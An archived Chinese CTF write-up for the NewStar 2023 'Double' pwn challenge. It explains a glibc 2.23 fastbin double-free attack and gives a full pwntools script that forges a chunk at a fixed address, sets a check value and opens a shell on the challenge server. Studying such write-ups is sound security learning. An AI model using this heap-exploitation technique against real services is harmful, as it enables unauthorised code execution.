---
title: newstar2023 week4 - Double
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/10/17/W4_Double
published_at: '2023-10-17'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- House of Spirit
- heap - fastbin
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:e0b661dbd18974aca98ded0cbcd5e638a6ac1b1c5ca55897ead2e3a823e3ac4b
---

> **原文标题**：newstar2023 week4 - Double
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/10/17/W4_Double>
> **发布日期**：2023-10-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`Double`, NX on, PIE off, Canary on, RELRO full
ghidra分析为64位程序

## 解题思路

堆入门题，打开了我学习堆的大门

题目要求`check_num[2] = 0x666`就可以给shell，由于目标libc是2.23，
所以可以直接利用fastbin的double free，伪造一个块到check_num上
（size已经帮我们伪造好了）

## 前置知识

fastbin double free由于检查少，因此较为简单，但是仍要注意：
必须隔一个释放，且必须把需要伪造的块头处理好

![double free legend](./images/01.webp)

## EXPLOIT

```iseeu
from pwn import *
sh = remote('node4.buuoj.cn', 29665)

def add(idx:int, con:bytes=b'what'):
    sh.recvuntil(b'>')
    sh.sendline(b'1')
    sh.recvuntil(b'idx')
    sh.sendline(str(idx).encode())
    sh.recvuntil(b'ent')
    sh.sendline(con)

def rem(idx:int):
    sh.recvuntil(b'>')
    sh.sendline(b'2')
    sh.recvuntil(b'idx')
    sh.sendline(str(idx).encode())

def chk():
    sh.recvuntil(b'>')
    sh.sendline(b'3')

add(0)
add(1)
rem(0)
rem(1)
rem(0)

add(0, p64(0x602060)) # fd override (chunk 0 now points to fake chunk)
add(1)
add(2)

add(3, p64(0x666)) # fake chunk allocated
chk()
sh.interactive()
```

Done.
